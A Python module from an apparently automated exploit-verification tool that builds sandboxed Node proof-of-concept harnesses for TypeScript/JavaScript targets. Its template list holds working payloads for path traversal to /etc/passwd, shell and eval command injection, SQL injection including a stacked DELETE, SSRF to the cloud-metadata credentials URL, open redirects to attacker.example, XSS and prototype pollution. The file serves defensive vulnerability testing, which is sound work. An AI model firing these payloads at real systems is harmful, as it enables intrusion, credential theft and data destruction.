"""Exploit arsenal for TypeScript / JavaScript targets.

Same contract as `arsenal.py`: each template targets one CWE with one technique and
produces a self-contained program that runs inside the Node sandbox, drives the
vulnerable function with attacker input, and reports impact through a structured marker.

The harness is CommonJS so it can intercept `require` and install framework stubs, while
`tsx` transpiles the TypeScript target on import. Impact is proven by instrumenting the
real Node APIs rather than by reading the return value:

  * command / code injection - a canary file the injected command must create
  * path traversal           - the realpath the fs call actually resolved to, checked
                               against the directory it was supposed to stay inside
  * SQL / NoSQL injection    - the attacker marker appearing in the *statement* argument
                               of a recorded query call (a parameterised query keeps it in
                               the values argument instead)
  * SSRF                     - the URL the application actually handed to fetch
  * open redirect            - the location the application actually redirected to
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from pathlib import Path
from typing import Any

from ..models import Exploit, Finding, _uid
from .arsenal import Template

CANARY_PATH = "/tmp/spectre-canary/pwned"
SQL_MARKER = "SPX7Q2"
SSRF_TARGET = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
EVIL_REDIRECT = "https://attacker.example/landed"
# The harness chdir's here before importing the target, so `process.cwd()`-relative paths
# in the target resolve into writable tmpfs instead of the read-only mount.
WORK_DIR = "/tmp/work"
BASE_DIR = f"{WORK_DIR}/content/guides"

# Substituted with str.replace rather than str.format: the harness is full of JS braces,
# and doubling every one of them is how a subtle escaping bug gets shipped.
HARNESS = r"""
"use strict";
/* Spectre proof-of-concept. Generated. Runs only inside the sandbox container. */
const Module = require("module");
const fs = require("fs");
const nodePath = require("path");
const cp = require("child_process");

const CANARY = "@@CANARY@@";
const SQL_MARKER = "@@SQL_MARKER@@";
const MODULE_PATH = "@@MODULE_PATH@@";
const FUNC = "@@FUNC@@";
const PAYLOAD = @@PAYLOAD@@;
const PARAM_INDEX = @@PARAM_INDEX@@;
const PARAM_ARITY = @@PARAM_ARITY@@;
const CWE = "@@CWE@@";
const TECHNIQUE = "@@TECHNIQUE@@";
const BASE_DIR = "@@BASE_DIR@@";
const WORK_DIR = "@@WORK_DIR@@";

const RESULT = { outcome: "failed", exploited: false, reasons: [],
                 cwe: CWE, technique: TECHNIQUE, func: FUNC };
const RECORDS = [];    // calls made on stubbed collaborators (db clients, etc.)
const FS_OPS = [];     // every filesystem path the target actually touched
const OUTBOUND = [];   // every URL handed to fetch
const CHILD = [];      // every command string handed to a shell
const REDIRECTS = [];
const RESPONSES = [];  // status + body of every response the handler produced
const OBSERVATIONS = [];

function note(msg) { OBSERVATIONS.push(String(msg).slice(0, 400)); }
function canaryExists() { try { return fs.existsSync(CANARY); } catch { return false; } }

/* Recording is gated on this flag. Node's own module loader calls fs.readFileSync to
 * read the target source and its dependencies; without the gate, merely importing the
 * module is recorded as a read outside BASE_DIR and every run reports a path traversal
 * that never happened. Only the handler invocation is evidence. */
let ARMED = false;

/* ------------------------------------------------------------------ *
 * Instrument the real Node APIs. Recording is not stubbing: the calls
 * still happen, so a command injection genuinely executes and a file
 * read genuinely resolves - which is what makes the evidence real.
 * ------------------------------------------------------------------ */
for (const fn of ["readFileSync", "readFile", "createReadStream", "writeFileSync",
                  "writeFile", "appendFileSync", "unlinkSync", "rmSync", "readdirSync"]) {
  const orig = fs[fn];
  if (typeof orig !== "function") continue;
  fs[fn] = function (...args) {
    if (ARMED) {
      const p = String(args[0]);
      let real = p;
      try { real = fs.realpathSync(p); } catch { /* unresolved is itself evidence */ }
      FS_OPS.push({ fn, path: p, real,
                    existed: (() => { try { return fs.existsSync(real); } catch { return false; } })() });
    }
    return orig.apply(this, args);
  };
}

for (const fn of ["execSync", "exec", "execFileSync", "spawnSync"]) {
  const orig = cp[fn];
  if (typeof orig !== "function") continue;
  cp[fn] = function (...args) {
    if (ARMED) {
      CHILD.push(String(args[0]));
      note("target executed a command: " + String(args[0]).slice(0, 200));
    }
    return orig.apply(this, args);
  };
}

const realFetch = globalThis.fetch;
globalThis.fetch = async function (input, init) {
  const url = typeof input === "string" ? input : String(input && input.url ? input.url : input);
  if (ARMED) {
    OUTBOUND.push(url);
    note("target made an outbound request to: " + url);
  }
  // No network in the container; returning a stub keeps the flow going so later
  // sinks are still reached, and the recorded URL is the evidence.
  return { ok: true, status: 200, text: async () => "spectre-stubbed-response",
           json: async () => ({}), body: null };
};

/* A recording Proxy stands in for collaborators the harness cannot construct (a database
 * client, an SDK). Every property access returns a recorder, and every call is logged
 * with its arguments, so an injected marker inside a SQL string is visible. */
function makeRecorder(label, depth) {
  if (depth > 4) return undefined;
  return new Proxy(function () {}, {
    get(_t, prop) {
      if (prop === "then" || prop === "catch" || prop === "finally") return undefined;
      if (typeof prop === "symbol") return undefined;
      if (prop === "inspect" || prop === "toString") return () => label;
      // JSON.stringify would otherwise recurse into the recorder and ultimately return
      // undefined for a function, which then breaks every downstream String operation.
      if (prop === "toJSON") return () => "[recorder " + label + "]";
      return (...args) => {
        RECORDS.push({ target: label, method: String(prop),
                       args: args.map((a) => { try { return JSON.stringify(a); } catch { return String(a); } }) });
        return makeRecorder(label + "." + String(prop), depth + 1);
      };
    },
    apply(_t, _thisArg, args) {
      RECORDS.push({ target: label, method: "()",
                     args: args.map((a) => { try { return JSON.stringify(a); } catch { return String(a); } }) });
      return makeRecorder(label + "()", depth + 1);
    },
  });
}

/* An unauthenticated Request, for the missing-authorisation test. No Authorization
 * header and no session cookie: if the handler still completes, authorisation is not
 * enforced. Query parameters are benign, because the question is access, not injection. */
function makeRequestStub() {
  const qs = "op=user&name=alice&id=sample&host=127.0.0.1&url=https://api.internal.example.com/x&t=sessions&next=/dashboard";
  const headers = new Map();
  return {
    url: "http://localhost/api/tools?" + qs,
    method: "GET",
    headers: { get: (k) => headers.get(String(k).toLowerCase()) ?? null,
               has: (k) => headers.has(String(k).toLowerCase()),
               forEach: () => {} },
    nextUrl: { searchParams: new URLSearchParams(qs), pathname: "/api/tools",
               host: "localhost", origin: "http://localhost" },
    json: async () => ({}),
    text: async () => "",
    formData: async () => new Map(),
    cookies: { get: () => undefined },
  };
}

/* Framework modules are stubbed so the target imports without a full Next.js runtime.
 * zod is deliberately NOT stubbed: schema validation is the control under test. */
const STUBS = {
  "next/server": (() => {
    class NextResponse {
      constructor(body, init) {
        this.body = body;
        this.status = (init && init.status) || 200;
        RESPONSES.push({ status: this.status, body: String(body).slice(0, 200) });
      }
      static json(body, init) {
        const status = (init && init.status) || 200;
        RESPONSES.push({ status, body: (() => { try { return JSON.stringify(body); } catch { return String(body); } })().slice(0, 200) });
        return { status, body };
      }
      static redirect(url, status) {
        REDIRECTS.push(String(url));
        RESPONSES.push({ status: status || 307, body: String(url) });
        return { status: status || 307, url: String(url) };
      }
      static rewrite(url) { return { url: String(url) }; }
      static text(t) { RESPONSES.push({ status: 200, body: String(t).slice(0, 200) }); return { body: String(t) }; }
    }
    return { NextResponse, NextRequest: class {} };
  })(),
  "next/navigation": {
    notFound: () => { const e = new Error("NEXT_NOT_FOUND"); e.digest = "NEXT_NOT_FOUND"; e.code = 404; throw e; },
    redirect: (url) => { REDIRECTS.push(String(url)); const e = new Error("NEXT_REDIRECT"); e.digest = "NEXT_REDIRECT"; e.url = String(url); throw e; },
    permanentRedirect: (url) => { REDIRECTS.push(String(url)); throw new Error("NEXT_REDIRECT"); },
    revalidatePath: () => {},
    revalidateTag: () => {},
    useRouter: () => makeRecorder("router", 0),
    useSearchParams: () => makeRecorder("searchParams", 0),
    useParams: () => ({}),
  },
  "next/headers": {
    cookies: () => makeRecorder("cookies", 0),
    headers: () => makeRecorder("headers", 0),
    draftMode: () => ({ isEnabled: false }),
  },
  "next/link": { __esModule: true, default: (props) => props },
  "@supabase/supabase-js": {
    createClient: (...a) => { RECORDS.push({ target: "supabase", method: "createClient",
      args: a.map((x) => { try { return JSON.stringify(x); } catch { return String(x); } }) });
      return makeRecorder("supabase", 0); },
  },
  react: { __esModule: true, default: makeRecorder("React", 0),
           createElement: (t, p) => ({ type: t, props: p || {} }),
           Fragment: "Fragment", useState: () => [null, () => {}],
           useEffect: () => {}, useMemo: (f) => f(), useCallback: (f) => f,
           useRef: () => ({ current: null }), useContext: () => ({}) },
  "react-dom": { __esModule: true, default: makeRecorder("ReactDOM", 0) },
};
const origLoad = Module._load;
Module._load = function (request, parent, isMain) {
  if (Object.prototype.hasOwnProperty.call(STUBS, request)) return STUBS[request];
  return origLoad.apply(this, arguments);
};

/* Resolve the `@/*` path alias that essentially every Next.js/TS project uses. tsx would
 * pick this up from tsconfig.json, but the harness chdir's into writable tmpfs before
 * importing, so the config is no longer where the resolver looks. Doing it explicitly
 * keeps the PoC independent of the target's build configuration. */
const origResolve = Module._resolveFilename;
Module._resolveFilename = function (request, ...rest) {
  if (typeof request === "string" && request.startsWith("@/")) {
    const mapped = "/target/" + request.slice(2);
    for (const cand of [mapped, mapped + ".ts", mapped + ".tsx", mapped + ".js",
                        mapped + ".mjs", mapped + "/index.ts", mapped + "/index.tsx",
                        mapped + "/index.js"]) {
      try { if (fs.existsSync(cand)) return origResolve.call(this, cand, ...rest); } catch {}
    }
  }
  return origResolve.call(this, request, ...rest);
};

/* ------------------------------------------------------------------ */

function emit() {
  RESULT.observations = OBSERVATIONS.slice(0, 20);
  RESULT.fs_ops = FS_OPS.slice(0, 12);
  RESULT.records = RECORDS.slice(0, 12);
  RESULT.outbound = OUTBOUND.slice(0, 8);
  RESULT.redirects = REDIRECTS.slice(0, 8);
  RESULT.responses = RESPONSES.slice(0, 6);
  RESULT.child = CHILD.slice(0, 8);
  RESULT.canary = canaryExists();
  console.log("SPECTRE_IMPACT:" + JSON.stringify(RESULT));
}

function escaped(value) {
  return String(value)
    .replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;").replace(/'/g, "&#39;");
}

function judge(outputText) {
  const text = String(outputText == null ? "" : outputText);
  const reasons = [];
  let exploited = false;

  if (canaryExists()) {
    exploited = true;
    reasons.push("canary file created: injected code executed inside the container");
  }

  // Path traversal: the resolved path left the directory the read was confined to.
  const base = nodePath.resolve(BASE_DIR);
  for (const op of FS_OPS) {
    const real = nodePath.resolve(op.real || op.path);
    if (!real.startsWith(base + nodePath.sep) && real !== base && op.fn !== "readdirSync") {
      exploited = true;
      reasons.push(`${op.fn} resolved outside the intended directory: ${real}`);
      break;
    }
  }
  if (/root:.*:0:0:/.test(text)) {
    exploited = true;
    reasons.push("response contains /etc/passwd content");
  }

  // Injection: the marker reached a *statement* argument. A parameterised call keeps it
  // in the values argument, which is exactly the difference that matters.
  for (const rec of RECORDS) {
    const stmt = rec.args && rec.args[0] ? rec.args[0] : "";
    if (stmt.includes(SQL_MARKER)) {
      exploited = true;
      reasons.push(`attacker marker reached the statement argument of ${rec.target}.${rec.method}: ${stmt.slice(0, 180)}`);
      break;
    }
  }
  for (const cmd of CHILD) {
    if (cmd.includes(SQL_MARKER)) {
      exploited = true;
      reasons.push("attacker marker reached a shell command: " + cmd.slice(0, 180));
      break;
    }
  }

  for (const url of OUTBOUND) {
    if (/^https?:\/\/(169\.254\.|127\.|localhost|\[::1\]|10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|metadata)/.test(url)) {
      exploited = true;
      reasons.push("application fetched an internal or cloud-metadata address: " + url);
      break;
    }
  }

  for (const loc of REDIRECTS) {
    let host = "";
    try { host = new URL(loc, "http://localhost").hostname; } catch { host = ""; }
    if (host && !["localhost", "127.0.0.1", ""].includes(host)) {
      exploited = true;
      reasons.push("application redirected to an external host: " + loc);
      break;
    }
  }

  if (CWE === "CWE-79" && typeof PAYLOAD === "string" && PAYLOAD.includes("<")) {
    if (text.includes(PAYLOAD) && !text.includes(escaped(PAYLOAD))) {
      exploited = true;
      reasons.push("payload was emitted without HTML escaping");
    }
  }

  // Missing authorisation: the handler ran to completion for a caller with no
  // credentials. A 401/403 response means the control held.
  if (CWE === "CWE-862") {
    const rejected = RESPONSES.some((r) => r.status === 401 || r.status === 403);
    if (!rejected) {
      exploited = true;
      reasons.push("handler completed for an unauthenticated caller; no 401/403 was returned");
    } else {
      reasons.push("handler rejected the unauthenticated caller");
    }
  }

  return { exploited, reasons };
}

async function main() {
  // Give cwd-relative paths somewhere writable to land, then move before importing so
  // module-level `process.cwd()` resolves there rather than into the read-only mount.
  try {
    fs.mkdirSync(nodePath.dirname(CANARY), { recursive: true });
    fs.mkdirSync(BASE_DIR, { recursive: true });
    fs.writeFileSync(nodePath.join(BASE_DIR, "sample.json"), JSON.stringify({ id: "sample" }));
    fs.mkdirSync(WORK_DIR, { recursive: true });
    process.chdir(WORK_DIR);
  } catch (e) { note("workspace setup: " + String(e && e.message)); }

  let mod;
  try {
    mod = require(MODULE_PATH);
    note("imported target module: " + MODULE_PATH);
  } catch (e) {
    RESULT.outcome = "error";
    RESULT.error = `${e && e.name}: ${e && e.message}`.slice(0, 400);
    note("import failed: " + RESULT.error);
    emit();
    return;
  }

  const fn = mod && mod[FUNC];
  if (typeof fn !== "function") {
    RESULT.outcome = "error";
    RESULT.error = `export ${JSON.stringify(FUNC)} is not a function`;
    emit();
    return;
  }

  const arity = PARAM_ARITY > 0 ? PARAM_ARITY : Math.max(fn.length, PARAM_INDEX + 1);
  const args = [];
  for (let i = 0; i < arity; i++) {
    // An authorisation test is not an injection test: the handler needs a well-formed
    // Request with no credentials, not a payload string. Feeding it "" makes `new URL("")`
    // throw, which records a harness bug as a defensive success.
    args.push(i === PARAM_INDEX
      ? (CWE === "CWE-862" ? makeRequestStub() : PAYLOAD)
      : makeRecorder("arg" + i, 0));
  }

  let output;
  try {
    ARMED = true;
    output = await fn.apply(null, args);
    ARMED = false;
  } catch (e) {
    ARMED = false;
    const msg = String((e && e.message) || e);
    RESULT.exception = `${e && e.name}: ${msg}`.slice(0, 400);
    note("target threw: " + RESULT.exception);
    const verdict = judge("");
    if (verdict.exploited) {
      RESULT.exploited = true;
      RESULT.reasons = verdict.reasons;
      RESULT.outcome = "exploited";
    } else if (e && (e.code === 404 || e.digest === "NEXT_NOT_FOUND")) {
      RESULT.outcome = "blocked";
      RESULT.blocked_by = "handler rejected the input (404)";
    } else {
      RESULT.outcome = "error";
    }
    emit();
    return;
  }

  let text = "";
  try {
    const serialised = typeof output === "string" ? output : JSON.stringify(output);
    // JSON.stringify returns undefined for functions and some proxies; never let that
    // propagate into a `.slice()` and turn a proven exploit into a harness error.
    text = serialised === undefined ? String(output) : serialised;
  } catch { text = String(output); }
  const verdict = judge(text);
  RESULT.response_excerpt = text.slice(0, 900);
  RESULT.exploited = verdict.exploited;
  RESULT.reasons = verdict.reasons;
  if (verdict.exploited) {
    RESULT.outcome = "exploited";
  } else if (FS_OPS.length || RECORDS.length || OUTBOUND.length || REDIRECTS.length || CHILD.length) {
    // The sink was reached and the payload did not achieve impact: a control held.
    RESULT.outcome = "blocked";
    RESULT.blocked_by = "sink reached, impact not achieved";
  } else {
    RESULT.outcome = "failed";
  }
  emit();
}

main().catch((e) => {
  RESULT.outcome = "error";
  RESULT.error = `harness failure: ${e && e.stack ? e.stack.slice(0, 500) : String(e)}`;
  emit();
});
"""

# Filler payloads for parameters the exploit does not target, so the function under test
# receives something type-shaped rather than undefined.
ENTROPY_HARNESS_TS = r"""
"use strict";
/* Spectre PoC: insecure-random token enumeration. Generated. */
const Module = require("module");
const MODULE_PATH = "@@MODULE_PATH@@";
const FUNC = "@@FUNC@@";
const RESULT = { outcome: "failed", exploited: false, reasons: [], cwe: "CWE-338",
                 technique: "prng-enumeration", func: FUNC };

function emit() { console.log("SPECTRE_IMPACT:" + JSON.stringify(RESULT)); }

const STUBS = {
  "next/server": { NextResponse: { json: (b) => ({ body: b }) } },
  "next/navigation": { notFound: () => { throw new Error("404"); }, redirect: () => {} },
  "next/headers": { cookies: () => ({}), headers: () => ({}) },
  react: { createElement: () => ({}) },
};
const origLoad = Module._load;
Module._load = function (request, ...rest) {
  if (Object.prototype.hasOwnProperty.call(STUBS, request)) return STUBS[request];
  return origLoad.call(this, request, ...rest);
};

let mod;
try { mod = require(MODULE_PATH); } catch (e) {
  RESULT.outcome = "error";
  RESULT.error = `${e && e.name}: ${e && e.message}`.slice(0, 300);
  emit(); process.exit(0);
}
const fn = mod && mod[FUNC];
if (typeof fn !== "function") {
  RESULT.outcome = "error"; RESULT.error = "generator not found"; emit(); process.exit(0);
}

const samples = [];
try {
  for (let i = 0; i < 400; i++) samples.push(String(fn()));
} catch (e) {
  RESULT.outcome = "error"; RESULT.error = `${e && e.name}: ${e && e.message}`.slice(0, 300);
  emit(); process.exit(0);
}

const counts = new Map();
for (const s of samples) counts.set(s, (counts.get(s) || 0) + 1);
const distinct = counts.size;
const entropy = distinct > 1 ? Math.log2(distinct) : 0;
RESULT.samples = samples.length;
RESULT.distinct = distinct;
RESULT.entropy_bits = Math.round(entropy * 100) / 100;
RESULT.most_common = [...counts.entries()].sort((a, b) => b[1] - a[1]).slice(0, 3);
if (distinct < 1000 || entropy < 40) {
  RESULT.outcome = "exploited";
  RESULT.exploited = true;
  RESULT.reasons = [`generator produced only ${distinct} distinct values in ${samples.length} calls (${entropy.toFixed(1)} bits); the token space is enumerable almost instantly`];
} else {
  RESULT.reasons = [`realised keyspace ${distinct} (${entropy.toFixed(1)} bits)`];
}
emit();
"""


@dataclass
class TSContext:
    module_path: str
    func: str
    param_index: int
    param_arity: int


def build_poc(
    finding: Finding,
    template: Template,
    ctx: TSContext,
    *,
    payload_override: str | None = None,
) -> str:
    payload = payload_override if payload_override is not None else template.payload
    out = HARNESS
    for token, value in (
        ("@@CANARY@@", CANARY_PATH),
        ("@@SQL_MARKER@@", SQL_MARKER),
        ("@@MODULE_PATH@@", ctx.module_path),
        ("@@FUNC@@", ctx.func),
        ("@@PAYLOAD@@", _js_literal(payload)),
        ("@@PARAM_INDEX@@", str(ctx.param_index)),
        ("@@PARAM_ARITY@@", str(ctx.param_arity)),
        ("@@CWE@@", finding.cwe),
        ("@@TECHNIQUE@@", template.technique),
        ("@@BASE_DIR@@", BASE_DIR),
        ("@@WORK_DIR@@", WORK_DIR),
    ):
        out = out.replace(token, value)
    return out


def build_entropy_poc(ctx: TSContext) -> str:
    out = ENTROPY_HARNESS_TS
    for token, value in (("@@MODULE_PATH@@", ctx.module_path), ("@@FUNC@@", ctx.func)):
        out = out.replace(token, value)
    return out


def _js_literal(value: Any) -> str:
    """Render a payload as a JS literal.

    JSON string escaping is the right encoding here: it keeps embedded quotes, newlines,
    and NUL bytes intact, which matters because several payloads are precisely about
    quote and newline handling.
    """
    import json

    if isinstance(value, (bytes, bytearray)):
        return "Buffer.from(" + json.dumps(bytes(value).decode("latin-1")) + ", 'latin1')"
    if isinstance(value, (dict, list)):
        return json.dumps(value)
    return json.dumps(str(value))


def validate(code: str) -> str | None:
    """Cheap structural check: every placeholder must have been substituted.

    A leftover `@@TOKEN@@` produces a confusing Node syntax error inside a container,
    which costs a run and reads as a target failure rather than a Spectre bug.
    """
    left = re.findall(r"@@[A-Z_]+@@", code)
    if left:
        return f"unsubstituted placeholders: {sorted(set(left))}"
    return None


# --- technique catalogue ----------------------------------------------------
# Payloads are JavaScript-context strings. As in the Python arsenal, SQL payloads avoid
# UNION so they do not depend on the projection's column count.
TEMPLATES: list[Template] = [
    Template("CWE-22", "dotdot-traversal",
             "Escape the guides directory with ../ segments to read /etc/passwd.",
             "../../../../../../etc/passwd"),
    Template("CWE-22", "encoded-traversal",
             "Percent-encoded traversal, defeats naive string filters.",
             "..%2F..%2F..%2F..%2Fetc%2Fpasswd"),
    Template("CWE-22", "absolute-path",
             "path.join discards the base entirely when a segment is absolute.",
             "/etc/passwd"),
    Template("CWE-22", "null-byte-suffix",
             "Truncate the appended extension with a NUL byte.",
             "../../../../../../etc/passwd\u0000"),

    Template("CWE-78", "shell-metachar",
             "Terminate the intended command and run an attacker command.",
             f"127.0.0.1; touch {CANARY_PATH}; echo "),
    Template("CWE-78", "subshell-substitution",
             "$() runs even inside double quotes.",
             f"x$(touch {CANARY_PATH})"),
    Template("CWE-78", "backtick-substitution",
             "Legacy backticks survive filters that block $().",
             f"x`touch {CANARY_PATH}`"),
    Template("CWE-78", "newline-injection",
             "A literal newline starts a fresh command line.",
             f"x\ntouch {CANARY_PATH}\n"),
    Template("CWE-78", "pipe-chaining",
             "Pipe an attacker command's output back to the caller.",
             f"x | touch {CANARY_PATH}"),

    Template("CWE-89", "tautology-quoted",
             "Always-true predicate inside the quoted literal.",
             f"' OR '{SQL_MARKER}'='{SQL_MARKER}"),
    Template("CWE-89", "comment-termination",
             "Close the literal and comment out the rest of the statement.",
             f"admin'-- {SQL_MARKER}"),
    Template("CWE-89", "identifier-injection",
             "Identifiers cannot be bound, so an allowlist is the only control.",
             f"users WHERE 1=1 -- {SQL_MARKER}"),
    Template("CWE-89", "numeric-tautology",
             "Unquoted numeric context, where a leading quote is a syntax error.",
             f"1 OR 1=1 -- {SQL_MARKER}"),
    Template("CWE-89", "stacked-queries",
             "Terminate the statement and start a destructive second one.",
             f"sessions; DELETE FROM users WHERE '{SQL_MARKER}'='{SQL_MARKER}"),

    Template("CWE-918", "cloud-metadata",
             "Point the server at the instance metadata service to steal cloud creds.",
             SSRF_TARGET),
    Template("CWE-918", "localhost-probe",
             "Reach a loopback service that is not externally exposed.",
             "http://127.0.0.1:6379/"),
    Template("CWE-918", "internal-range",
             "Pivot into the private network range.",
             "http://10.0.0.5/admin"),

    Template("CWE-601", "external-redirect",
             "Send the victim to an attacker-controlled site after login.",
             EVIL_REDIRECT),
    Template("CWE-601", "javascript-scheme",
             "A javascript: URL executes in the victim's browser on navigation.",
             "javascript:alert(document.domain)"),
    Template("CWE-601", "protocol-relative",
             "Protocol-relative URLs bypass naive http(s) prefix checks.",
             "//attacker.example/landed"),

    Template("CWE-79", "script-tag", "Reflect a script element.",
             "<script>alert('SPX')</script>"),
    Template("CWE-79", "attribute-breakout", "Escape an attribute context.",
             '\"><img src=x onerror=alert(1)>'),

    Template("CWE-95", "direct-eval", "Evaluate attacker source directly.",
             f"require('child_process').execSync('touch {CANARY_PATH}')"),

    Template("CWE-862", "unauth-route-call",
             "Call the handler with no credentials at all; if it completes, "
             "authorisation is not enforced.", ""),

    # --- Classes with no payload to inject ---------------------------------
    # These need a template only so `RedStrategy.plan` will queue them - it filters on
    # `for_cwe()`, so a class with no template is never attacked at all and
    # `_static_verify` becomes dead code for exactly the cases it was written for.
    Template("CWE-798", "credential-recovery",
             "Recover the credential verbatim from source. Proven by extraction, not "
             "by execution.", ""),
    Template("CWE-338", "prng-enumeration",
             "Call the generator repeatedly and measure the realised keyspace.", ""),
    Template("CWE-327", "weak-primitive-confirmation",
             "Confirm the broken primitive is used for a security-bearing value.", ""),
    Template("CWE-16", "insecure-config-confirmation",
             "Confirm the insecure configuration is present.", ""),
    Template("CWE-295", "tls-verification-disabled",
             "Confirm certificate validation is disabled.", ""),
    Template("CWE-749", "browser-key-exfil",
             "Confirm a service-role or server-only credential is reachable from client "
             "code.", ""),
    Template("CWE-522", "service-role-exfil",
             "Confirm a service-role key is embedded where the browser can read it.", ""),
    Template("CWE-1321", "proto-key-injection",
             "Inject __proto__ through a parsed object to pollute the prototype chain.",
             '{"__proto__":{"polluted":"SPX"}}'),
    Template("CWE-208", "timing-oracle",
             "Confirm a non-constant-time comparison guards a secret.", ""),
    Template("CWE-489", "debug-info-leak",
             "Confirm debug output or stack traces are reachable in production.", ""),
]

# Classes whose impact is proven without injecting a payload.
STATIC_ONLY_CWES = {"CWE-798", "CWE-327", "CWE-338", "CWE-16", "CWE-295", "CWE-489",
                    "CWE-749", "CWE-522", "CWE-208", "CWE-1321"}

CONTEXT_TECHNIQUES: dict[str, set[str]] = {
    "quoted": {"tautology-quoted", "comment-termination", "stacked-queries"},
    "unquoted": {"numeric-tautology", "stacked-queries"},
    "identifier": {"identifier-injection", "numeric-tautology"},
}


class TSArsenal:
    def __init__(self, extra: list[dict[str, Any]] | None = None):
        self.templates = list(TEMPLATES)
        for e in extra or []:
            try:
                self.templates.append(Template(
                    cwe=e["cwe"], technique=e["technique"], summary=e.get("summary", "learned"),
                    payload=e.get("payload", ""),
                ))
            except KeyError:
                continue

    def for_cwe(self, cwe: str, context: str = "") -> list[Template]:
        cands = [t for t in self.templates if t.cwe == cwe]
        if not context:
            return cands
        fitting = [t for t in cands if not t.contexts or context in t.contexts]
        return fitting or cands

    @staticmethod
    def is_static_only(finding: Finding) -> bool:
        return finding.cwe in STATIC_ONLY_CWES

    def build(
        self, finding: Finding, template: Template, ctx: TSContext,
        *, payload_override: str | None = None, hypothesis: str = "",
        author_model: str = "", structure_features: dict[str, Any] | None = None,
    ) -> Exploit:
        payload = payload_override if payload_override is not None else template.payload
        code = build_poc(finding, template, ctx, payload_override=payload_override)
        err = validate(code)
        if err:
            raise ValueError(f"generated TS PoC for {template.technique} is invalid: {err}")
        return Exploit(
            id=_uid("exp", finding.id, template.technique, str(payload)[:40]),
            finding_id=finding.id, cwe=finding.cwe, technique=template.technique,
            hypothesis=hypothesis or template.summary, code=code,
            payload=payload if isinstance(payload, str) else repr(payload),
            author_model=author_model, structure_features=structure_features or {},
        )


def templates_by_cwe() -> dict[str, list[str]]:
    out: dict[str, list[str]] = {}
    for t in TEMPLATES:
        out.setdefault(t.cwe, []).append(t.technique)
    return out


def module_path_for(rel_file: str) -> str:
    """Absolute in-container path for a source file relative to the target root."""
    return "/target/" + rel_file.replace("\\", "/").lstrip("/")


def discover_env_vars(root: Path | str) -> dict[str, str]:
    """Env vars the target dereferences, so importing it does not throw at load time."""
    found: dict[str, str] = {}
    base = Path(root)
    files = [base] if base.is_file() else [
        p for p in sorted(base.rglob("*"))
        if p.suffix in (".ts", ".tsx", ".js", ".jsx", ".mjs")
        and "node_modules" not in p.parts and ".next" not in p.parts
    ][:400]
    pattern = re.compile(r"process\.env\.([A-Za-z_][A-Za-z0-9_]*)")
    for p in files:
        try:
            text = p.read_text(errors="replace")
        except OSError:
            continue
        for m in pattern.finditer(text):
            found.setdefault(m.group(1), f"spectre-dummy-{m.group(1).lower()}")
        if len(found) > 60:
            break
    return found
